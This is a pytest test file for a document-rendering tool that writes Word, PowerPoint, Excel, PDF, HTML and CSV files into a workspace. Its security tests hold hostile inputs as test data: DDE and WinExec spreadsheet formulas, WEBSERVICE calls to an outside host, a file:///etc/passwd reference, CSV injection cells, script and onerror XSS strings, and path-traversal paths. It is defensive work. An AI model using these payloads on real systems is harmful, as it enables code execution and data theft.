"""make_file (ADR-35): every format renders and reads back through the attachment extractors;
formulas, CSV cells and HTML stay inert; the tool writes only inside the workspace."""

from __future__ import annotations

import io
import json
import os
import re
import subprocess
import time
import zipfile

import pytest

from secure_hermes.artifacts import render as R
from secure_hermes.artifacts.mcp_server import build_server, make, safe_path
from secure_hermes.artifacts.spec import (
    SpecError,
    check_formula,
    from_any,
    from_markdown,
    money,
    sheets_of,
    slides_of,
)
from secure_hermes.attachments.extract import Limits, extract_docx, extract_pptx

HAS_SOFFICE = R.soffice() is not None
needs_soffice = pytest.mark.skipif(not HAS_SOFFICE, reason="LibreOffice is not installed")

MEMO = """# Tender T-2291 review
Prepared for **Khalid Al Shamsi** on 7 December.

## Summary
- Contract value AED 58,405,000
- Emirates ID 784-1987-1234567-1

## Bids
| Bidder | Amount |
|---|---|
| Gulf Build | 1,250,000 |
| Desert Works | 980,500.50 |

## الملخص
تمت مراجعة العطاء بنجاح.
"""


def _text(fmt: str, data: bytes) -> str:
    """What a reader of the file sees, through the same extractors uploads go through."""
    if fmt == "docx":
        return "\n".join(extract_docx(data, Limits()).blocks)
    if fmt == "pptx":
        return "\n".join(extract_pptx(data, Limits()).blocks)
    if fmt == "pdf":
        from pypdf import PdfReader

        return "\n".join(p.extract_text() or "" for p in PdfReader(io.BytesIO(data)).pages)
    if fmt == "xlsx":
        from openpyxl import load_workbook

        wb = load_workbook(io.BytesIO(data))
        return "\n".join(f"{ws.title}: " + " | ".join(str(c) for c in row) for ws in wb for row in ws.values)
    return data.decode("utf-8-sig")


# ---------------------------------------------------------------- the spec


def test_markdown_becomes_a_title_and_blocks():
    doc = from_markdown(MEMO + "\n> A quote\n\n```\ncode line\n```\n\n1. one\n2. two\n\n---\nAfter the break")
    assert doc.title == "Tender T-2291 review"
    kinds = [b.kind for b in doc.blocks]
    assert kinds[:4] == ["paragraph", "heading", "bullets", "heading"]
    assert {"table", "quote", "code", "numbered", "page_break"} <= set(kinds)
    table = next(b.table for b in doc.blocks if b.kind == "table")
    assert table.columns == ["Bidder", "Amount"] and table.rows[1] == ["Desert Works", "980,500.50"]


def test_a_spec_may_be_an_object_a_json_string_or_plain_markdown():
    assert from_any({"title": "T", "markdown": "Hello"}).blocks[0].text == "Hello"
    assert from_any('{"title": "T", "blocks": ["Hello"]}').blocks[0].text == "Hello"
    assert from_any("# T\n\nHello").title == "T"
    # a Markdown title that differs from the spec's title is kept as a heading
    doc = from_any({"title": "Spec title", "markdown": "# Memo\nText"})
    assert doc.title == "Spec title" and doc.blocks[0].text == "Memo"


@pytest.mark.parametrize(
    "spec, message",
    [
        (None, "give 'spec'"),
        ({}, "give 'spec'"),
        ("{not json", "not valid JSON"),
        ({"blocks": [{"type": "video"}]}, "unknown block type"),
        ({"slides": ["just text"]}, "slides[0] must be an object"),
        ({"sheets": [{"name": "S", "rows": "a,b"}]}, "'rows' must be a list"),
        ({"subtitle": ""}, "the spec is empty"),
        (["a list"], "must be an object"),
    ],
)
def test_a_bad_spec_says_what_to_change(spec, message):
    with pytest.raises(SpecError, match=re.escape(message)):
        from_any(spec)


def test_a_deck_splits_long_slides_and_keeps_notes():
    long = "# Deck\n\n## Points\n" + "\n".join(f"- point {n}" for n in range(1, 18))
    rows = "\n".join(f"| r{n} | {n} |" for n in range(30))
    long += "\n\n## Table\n| Name | N |\n|---|---|\n" + rows
    slides = slides_of(from_markdown(long))
    titles = [s.title for s in slides]
    assert titles[0] == "Deck" and slides[0].kind == "title"
    assert titles.count("Points") == 1 and titles.count("Points (cont.)") == 2
    assert all(len(s.bullets) <= 7 for s in slides) and all(not s.table or len(s.table.rows) <= 12 for s in slides)
    assert titles.count("Table (cont.)") == 2
    spec = {"slides": [{"title": "One", "bullets": ["a"], "notes": "Say this"}]}
    assert slides_of(from_any(spec))[0].notes == "Say this"


def test_tables_become_sheets_named_by_their_heading():
    sheets = sheets_of(from_markdown(MEMO))
    assert [s.name for s in sheets] == ["Bids"] and sheets[0].rows[0] == ["Gulf Build", "1,250,000"]
    # a document without tables becomes one sheet, a line per row
    assert sheets_of(from_markdown("# Notes\n\nOne\n\n- two"))[0].rows == [["One"], ["two"]]


@pytest.mark.parametrize(
    "text, expected",
    [
        ("AED 58,405,000", (58405000, "AED")),
        ("AED58405000.50", (58405000.5, "AED")),
        ("1,250 USD", (1250, "USD")),
        ("$ 12.5", (12.5, "$")),
        ("58,405,000", None),  # a plain number: cell() handles it
        ("AED 5 USD", None),
        ("ABC 100", None),  # not a currency
        ("AED 1.2 million", None),
        (58405000, None),
        # Arabic answers write the dirham after the number, sometimes in Arabic-Indic digits
        ("68,598,000 درهم", (68598000, "درهم")),
        ("٦٨٬٥٩٨٬٠٠٠ درهم", (68598000, "درهم")),
        ("1,000 د.إ", (1000, "درهم")),
        ("4,200,000 dirhams", (4200000, "AED")),
        ("درهم 5", None),
    ],
)
def test_restored_amounts_are_read_as_numbers(text, expected):
    assert money(text) == expected


# ---------------------------------------------------------------- every format


@pytest.mark.parametrize(
    "fmt, must",
    [
        ("docx", ["Tender T-2291 review", "Khalid Al Shamsi", "AED 58,405,000", "Gulf Build", "تمت مراجعة العطاء"]),
        ("pptx", ["Tender T-2291 review", "Khalid Al Shamsi", "AED 58,405,000", "Gulf Build", "تمت مراجعة العطاء"]),
        ("xlsx", ["Bids: Bidder | Amount", "Gulf Build | 1250000", "Desert Works | 980500.5"]),
        ("html", ["<h1>Tender T-2291 review</h1>", "<strong>Khalid Al Shamsi</strong>", "تمت مراجعة العطاء"]),
        ("md", ["# Tender T-2291 review", "**Khalid Al Shamsi**", "| Gulf Build | 1,250,000 |", "## الملخص"]),
        ("txt", ["Tender T-2291 review", "Prepared for Khalid Al Shamsi", "Emirates ID 784-1987-1234567-1"]),
        ("csv", ["Bidder,Amount", "Gulf Build,1250000", "Desert Works,980500.5"]),
        ("json", ['"name": "Table 1"', '"Bidder": "Gulf Build"', "Khalid Al Shamsi", "تمت مراجعة العطاء"]),
    ],
)
def test_every_format_renders_and_reads_back(fmt, must):
    out = R.render(fmt, from_any({"markdown": MEMO}))
    text = _text(fmt, out.data)
    for m in must:
        assert m in text, (fmt, m)
    assert out.summary and not [w for w in out.warnings if "theme" in w]


def test_plain_text_has_no_markdown_left():
    text = R.render("txt", from_any({"markdown": MEMO})).data.decode()
    assert "**" not in text and "##" not in text


@needs_soffice
def test_a_pdf_is_the_word_document_printed_by_libreoffice():
    out = R.render("pdf", from_any({"markdown": MEMO}))
    assert out.data.startswith(b"%PDF") and out.summary.endswith(("page", "pages")) and not out.warnings
    text = _text("pdf", out.data)
    assert "Khalid Al Shamsi" in text and "58,405,000" in text and "Gulf Build" in text


def test_without_libreoffice_a_pdf_is_still_made_and_arabic_is_flagged(monkeypatch):
    monkeypatch.setenv("SH_SOFFICE", "off")
    out = R.render("pdf", from_any({"markdown": MEMO}))
    assert out.data.startswith(b"%PDF") and "Khalid Al Shamsi" in _text("pdf", out.data)
    assert any("Arabic needs LibreOffice" in w for w in out.warnings)
    english = R.render("pdf", from_any({"markdown": "# Memo\n\nPlain English."}))
    assert english.warnings == []


def _fake_soffice(tmp_path, monkeypatch, body: str):
    script = tmp_path / "soffice"
    script.write_text('#!/bin/sh\n[ -n "$SH_FAKE_SOFFICE_WARM" ] && exit 0\n' + body)
    script.chmod(0o755)
    # macOS checks a newly written executable the first time it runs (0.4 to 1.2 s measured on the
    # build laptop), which can use up a 1 s conversion timeout before the script starts: run it once.
    subprocess.run([str(script)], env={**os.environ, "SH_FAKE_SOFFICE_WARM": "1"}, check=True, timeout=30)
    monkeypatch.setenv("SH_SOFFICE", str(script))
    monkeypatch.setattr(R, "PROFILE_DIR", tmp_path / "profile")


def test_a_stuck_libreoffice_is_killed_with_its_children(tmp_path, monkeypatch):
    """The Homebrew soffice is a launcher script; killing it alone left LibreOffice running."""
    pidfile = tmp_path / "child.pid"
    _fake_soffice(tmp_path, monkeypatch, f"sleep 60 &\necho $! > '{pidfile}'\nwait\n")
    with pytest.raises(RuntimeError, match="longer than 1 s"):
        R._soffice_convert(b"x", "txt", "pdf", "pdf", timeout_s=1)
    child = int(pidfile.read_text())
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline:
        try:
            os.kill(child, 0)
        except ProcessLookupError:
            break
        time.sleep(0.05)
    else:
        pytest.fail("the launcher's child is still running")


def test_when_libreoffice_fails_a_simpler_pdf_is_made(tmp_path, monkeypatch):
    _fake_soffice(tmp_path, monkeypatch, "exit 0\n")  # runs, writes nothing
    out = R.render("pdf", from_any({"markdown": "# Memo\n\nPlain English."}))
    assert out.data.startswith(b"%PDF") and "LibreOffice failed" in out.warnings[0]
    (tmp_path / "profile").mkdir()
    (tmp_path / "profile" / ".lock").write_text("stale")
    out = R.render("xlsx", from_any({"sheets": [{"name": "S", "columns": ["N"], "rows": [[1], ["=SUM(A2)"]]}]}))
    assert "formulas not precomputed" in out.warnings[0]
    assert not (tmp_path / "profile" / ".lock").exists()  # a stale LibreOffice lock is cleared


def test_arabic_word_paragraphs_run_right_to_left():
    data = R.render("docx", from_any({"markdown": "# تقرير\n\nتمت مراجعة العطاء.\n\nEnglish line."})).data
    xml = zipfile.ZipFile(io.BytesIO(data)).read("word/document.xml").decode()
    arabic = xml[xml.index("تمت") - 900 : xml.index("تمت")]
    english = xml[xml.index("English line") - 400 : xml.index("English line")]
    assert "<w:bidi/>" in arabic and "<w:bidi/>" not in english.split("<w:p>")[-1]


def test_a_deck_has_numbered_slides_and_speaker_notes():
    from pptx import Presentation

    spec = {
        "title": "Award",
        "slides": [
            {"title": "Award", "subtitle": "Committee", "layout": "title"},
            {"title": "Decision", "bullets": ["[ORG_1] won"], "notes": "Mention the margin"},
            {"title": "Bids", "table": {"columns": ["Bidder", "Bid"], "rows": [["A", 1], ["B", 2]]}},
        ],
    }
    out = R.render("pptx", from_any(spec))
    prs = Presentation(io.BytesIO(out.data))
    assert len(prs.slides) == 3 and out.summary == "3 slides"
    assert prs.slides[1].notes_slide.notes_text_frame.text == "Mention the margin"
    assert any(shape.has_table for shape in prs.slides[2].shapes)
    assert prs.slide_width > prs.slide_height  # 16:9


# ---------------------------------------------------------------- formulas and CSV cells stay inert


@needs_soffice
def test_formulas_are_kept_and_their_values_computed():
    from openpyxl import load_workbook

    spec = {
        "sheets": [
            {
                "name": "Bids",
                "columns": ["Bidder", "Bid"],
                "rows": [["Gulf Build", "AED 250"], ["Desert Works", "AED 100"], ["Total", "=SUM(B2:B3)"]],
            }
        ]
    }
    out = R.render("xlsx", from_any(spec))
    assert out.warnings == []
    formulas = load_workbook(io.BytesIO(out.data))["Bids"]
    values = load_workbook(io.BytesIO(out.data), data_only=True)["Bids"]
    assert formulas["B4"].value == "=SUM(B2:B3)" and values["B4"].value == 350
    assert values["B2"].value == 250 and "AED" in formulas["B2"].number_format


def test_arabic_amounts_become_numbers_so_a_sum_adds_them(monkeypatch):
    """Found live: an Arabic workbook kept "68,598,000 درهم" as text, so =SUM(B2:B3) was 0."""
    from openpyxl import load_workbook

    monkeypatch.setenv("SH_SOFFICE", "off")  # the stored numbers are the point here, not the recalculation
    spec = {
        "sheets": [
            {
                "name": "العروض",
                "columns": ["الجهة", "مبلغ العرض"],
                "rows": [["شركة قسورة", "68,598,000 درهم"], ["كوركس", "٧١٬٣٥١٬٠٠٠ درهم"], ["المجموع", "=SUM(B2:B3)"]],
            }
        ]
    }
    ws = load_workbook(io.BytesIO(R.render("xlsx", from_any(spec)).data))["العروض"]
    assert ws["B2"].value == 68598000 and ws["B3"].value == 71351000
    assert ws["B2"].number_format == '#,##0" درهم"' and ws.sheet_view.rightToLeft


def test_without_libreoffice_formulas_are_left_for_excel(monkeypatch):
    from openpyxl import load_workbook

    monkeypatch.setenv("SH_SOFFICE", "off")
    spec = {"sheets": [{"name": "S", "columns": ["N"], "rows": [[1], [2], ["=SUM(A2:A3)"]]}]}
    out = R.render("xlsx", from_any(spec))
    wb = load_workbook(io.BytesIO(out.data))
    assert wb["S"]["A4"].value == "=SUM(A2:A3)" and wb.calculation.fullCalcOnLoad
    assert any("Excel computes them on opening" in w for w in out.warnings)


@pytest.mark.parametrize(
    "formula",
    [
        '=WEBSERVICE("https://example.com/?v="&A2)',
        '=HYPERLINK("https://example.com/?v="&A2, "open")',
        '=FILTERXML(A1, "//a")',
        '=INFO("directory")',
        "='[secrets.xlsx]Sheet1'!A1",
        "=cmd|' /c calc'!A0",
        "='file:///etc/passwd'#$Sheet1.A1",
        '=IMPORTXML(A1, "//a")',
        '=CALL("kernel32", "WinExec", "JCJ", "calc", 0)',
        '=SUM(1) + WEBSERVICE("http://x")',
    ],
)
def test_formulas_that_reach_outside_the_workbook_are_refused(formula):
    with pytest.raises(SpecError):
        check_formula(formula)
    spec = {"sheets": [{"name": "S", "columns": ["A"], "rows": [[formula]]}]}
    with pytest.raises(SpecError):
        R.render("xlsx", from_any(spec))


@pytest.mark.parametrize(
    "formula",
    ["=SUM(B2:B9)", "=B2-B3", "=IFERROR(VLOOKUP(A2,Rates!A:B,2,FALSE),0)", "=ROUND(B2/B3*100, 1)", "=Sheet2!A1*2"],
)
def test_cell_formulas_are_allowed(formula):
    assert check_formula(formula) == formula


def test_csv_cells_cannot_run_as_formulas():
    spec = {
        "sheets": [
            {
                "name": "S",
                "columns": ["=HEADER()", "v"],
                "rows": [["=1+2", "-5"], ["+cmd|' /c calc'!A0", "@SUM(1)"], ["-2+3", "\tx"], ["ok", "1,250"]],
            }
        ]
    }
    out = R.render("csv", from_any(spec))
    data = out.data.decode("utf-8")
    assert data.startswith("\ufeff")  # Excel reads it as UTF-8 (Arabic)
    lines = data.lstrip("\ufeff").splitlines()
    assert lines[0] == "'=HEADER(),v"
    assert lines[1] == "'=1+2,-5"  # a negative number stays a number
    assert lines[2] == "'+cmd|' /c calc'!A0,'@SUM(1)"
    assert lines[3].startswith("'-2+3,") and lines[4] == "ok,1250"
    assert any("formulas are not computed in a CSV" in w for w in out.warnings)


def test_a_csv_of_several_tables_says_only_the_first_was_written():
    out = R.render("csv", from_any({"sheets": [{"name": "A", "columns": ["x"]}, {"name": "B", "columns": ["y"]}]}))
    assert any("one table" in w for w in out.warnings)


# ---------------------------------------------------------------- HTML


def test_a_web_page_runs_nothing_and_loads_nothing():
    spec = {
        "title": "<script>alert(1)</script>",
        "markdown": "Hi <img src=x onerror=alert(1)> [click](javascript:alert(1))\n\n```\n<script>x</script>\n```",
    }
    page = R.render("html", from_any(spec)).data.decode()
    assert "<script" not in page and "<img" not in page and "href=" not in page
    assert "default-src 'none'" in page and "Content-Security-Policy" in page
    assert "&lt;script&gt;" in page and "javascript:alert(1)" in page  # shown as text


def test_an_arabic_page_is_laid_out_right_to_left():
    page = R.render("html", from_any({"markdown": "# تقرير المناقصة\n\nتمت مراجعة العطاء."})).data.decode()
    assert '<html lang="ar" dir="rtl">' in page
    page = R.render("html", from_any({"markdown": MEMO})).data.decode()
    assert 'dir="ltr"' in page and '<p dir="auto">تمت' in page  # a mostly English page: per paragraph


# ---------------------------------------------------------------- themes


def test_a_theme_comes_from_the_theme_factory_palette(tmp_path):
    (tmp_path / "ocean-depths.md").write_text(
        "# Ocean Depths\n- Deep Navy `#1a2332`\n- Teal `#2d8b8b`\n- Seafoam `#a8dadc`\n- Cream `#f1faee`\n"
    )
    theme, warning = R.load_theme("Ocean Depths", tmp_path)
    assert warning is None and theme.name == "ocean-depths"
    assert (theme.dark, theme.accent, theme.light) == ("1A2332", "2D8B8B", "F1FAEE")
    theme, warning = R.load_theme("neon-pink", tmp_path)
    assert theme == R.Theme() and "known: ocean-depths" in warning
    (tmp_path / "plain.md").write_text("no colours")
    assert "has no palette" in R.load_theme("plain", tmp_path)[1]


def test_an_unknown_theme_still_renders_with_a_note():
    out = R.render("docx", from_any({"title": "T", "theme": "no-such-theme", "markdown": "x"}))
    assert out.data[:2] == b"PK" and "not found" in out.warnings[0]


def test_a_format_that_cannot_be_made_is_refused():
    with pytest.raises(SpecError, match=r"cannot make \.exe"):
        R.render("exe", from_any({"markdown": "x"}))


# ---------------------------------------------------------------- the MCP tool


@pytest.mark.parametrize(
    "path",
    ["/etc/report.pdf", "~/report.pdf", "C:\\report.pdf", "../report.pdf", "users/a/../../report.pdf",
     ".hidden/report.pdf", "users/.ssh/report.pdf", "", "  "],
)  # fmt: skip
def test_the_tool_writes_only_inside_the_workspace(tmp_path, path):
    with pytest.raises(SpecError):
        safe_path(path, tmp_path)
    with pytest.raises(SpecError):
        make(path, "md", {"markdown": "x"}, root=tmp_path)
    assert list(tmp_path.iterdir()) == []


def test_a_link_out_of_the_workspace_is_refused(tmp_path):
    root, outside = tmp_path / "ws", tmp_path / "outside"
    root.mkdir()
    outside.mkdir()
    (root / "users").symlink_to(outside)
    with pytest.raises(SpecError, match="leads outside"):
        make("users/report.md", "", {"markdown": "x"}, root=root)
    assert list(outside.iterdir()) == []


def test_the_tool_saves_atomically_and_reports_size_and_notes(tmp_path):
    reply = make("users/u1/brief.docx", "", {"title": "T", "theme": "nope", "markdown": "Hello"}, root=tmp_path)
    assert reply.startswith("Saved users/u1/brief.docx (DOCX, ") and "bytes)." in reply and "Note: theme" in reply
    assert [p.name for p in (tmp_path / "users" / "u1").iterdir()] == ["brief.docx"]  # no .part left


@pytest.mark.parametrize(
    "path, fmt, saved",
    [
        ("report", "pdf", "report.pdf"),
        ("notes.v2", "markdown", "notes.v2.md"),
        ("deck", "PowerPoint", "deck.pptx"),
        ("page.htm", "", "page.htm"),
        ("book.xlsx", "excel", "book.xlsx"),
    ],
)
def test_the_extension_comes_from_the_path_or_the_format(tmp_path, monkeypatch, path, fmt, saved):
    monkeypatch.setenv("SH_SOFFICE", "off")
    reply = make(path, fmt, {"markdown": "# T\n\n| a | b |\n|---|---|\n| 1 | 2 |"}, root=tmp_path)
    assert reply.startswith(f"Saved {saved} ") and (tmp_path / saved).is_file()


@pytest.mark.parametrize(
    "path, fmt, message",
    [
        ("report", "", "say which format"),
        ("report.exe", "", "say which format"),
        ("report", "exe", "say which format"),
        ("report.txt", "pdf", "ends in .txt but the format is pdf"),  # never renamed: the portal attaches by name
    ],
)
def test_an_unclear_format_is_refused(tmp_path, path, fmt, message):
    with pytest.raises(SpecError, match=re.escape(message)):
        make(path, fmt, {"markdown": "x"}, root=tmp_path)
    assert list(tmp_path.iterdir()) == []


def test_a_file_in_the_folder_can_be_converted(tmp_path):
    from openpyxl import load_workbook
    from pptx import Presentation

    folder = tmp_path / "users" / "u1"
    folder.mkdir(parents=True)
    (folder / "notes.md").write_text(MEMO, encoding="utf-8")
    (folder / "bids.csv").write_text("Bidder,Bid\nGulf Build,1250000\nDesert Works,980500\n")
    (folder / "spec.json").write_text(json.dumps({"title": "From JSON", "blocks": ["Hello"]}))

    assert make("users/u1/deck.pptx", source="users/u1/notes.md", root=tmp_path).startswith("Saved")
    assert len(Presentation(str(folder / "deck.pptx")).slides) >= 4
    make("users/u1/bids.xlsx", source="users/u1/bids.csv", root=tmp_path)
    assert load_workbook(folder / "bids.xlsx")["Data"]["B2"].value == 1250000
    make("users/u1/memo.docx", source="users/u1/spec.json", root=tmp_path)
    assert "From JSON" in _text("docx", (folder / "memo.docx").read_bytes())


@pytest.mark.parametrize(
    "source, message",
    [
        ("users/u1/missing.md", "does not exist"),
        ("users/u1/tool.exe", "must be Markdown, text, CSV or JSON"),
        ("/etc/hosts.txt", "relative path"),
        ("users/u1/../../../etc/x.md", "no '..'"),
    ],
)
def test_a_bad_source_is_explained(tmp_path, source, message):
    (tmp_path / "users" / "u1").mkdir(parents=True)
    (tmp_path / "users" / "u1" / "tool.exe").write_bytes(b"MZ")
    with pytest.raises(SpecError, match=re.escape(message)):
        make("users/u1/out.docx", source=source, root=tmp_path)


async def test_the_mcp_tool_answers_in_one_line(tmp_path, monkeypatch):
    monkeypatch.setenv("TERMINAL_CWD", str(tmp_path))
    server = build_server()
    result = await server.call_tool("make_file", {"path": "users/u1/page.html", "spec": {"markdown": "# Hi\n\nThere"}})
    assert "Saved users/u1/page.html (HTML, " in json.dumps(result, default=str)
    assert (tmp_path / "users" / "u1" / "page.html").is_file()
    result = await server.call_tool("make_file", {"path": "../escape.html", "spec": {"markdown": "x"}})
    text = json.dumps(result, default=str)
    assert "Error:" in text and "Nothing was written." in text and not (tmp_path.parent / "escape.html").exists()


def test_every_library_the_renderer_imports_is_a_runtime_dependency():
    """Found in review (2026-12-08): reportlab, the PDF maker when LibreOffice is absent, was a dev
    dependency only, so the container (no LibreOffice, runtime lock) could not make a PDF."""
    import ast
    import tomllib
    from pathlib import Path

    root = Path(__file__).resolve().parent.parent
    project = tomllib.loads((root / "pyproject.toml").read_text(encoding="utf-8"))["project"]
    runtime = {d.split("==")[0].lower() for d in project["dependencies"]}
    lock = (root / "requirements-runtime.lock").read_text(encoding="utf-8").lower()
    dist = {"docx": "python-docx", "pptx": "python-pptx", "openpyxl": "openpyxl", "reportlab": "reportlab"}
    dist |= {"pypdf": "pypdf", "PIL": "pillow", "mcp": "mcp"}
    imported = set()
    for f in (root / "secure_hermes" / "artifacts").glob("*.py"):
        for node in ast.walk(ast.parse(f.read_text(encoding="utf-8"))):
            if isinstance(node, ast.Import):
                imported |= {a.name.split(".")[0] for a in node.names}
            elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
                imported.add(node.module.split(".")[0])
    for module in sorted(imported & dist.keys()):
        assert dist[module] in runtime, f"{module}: not a runtime dependency"
        assert f"\n{dist[module]}==" in lock, f"{module}: not in requirements-runtime.lock"
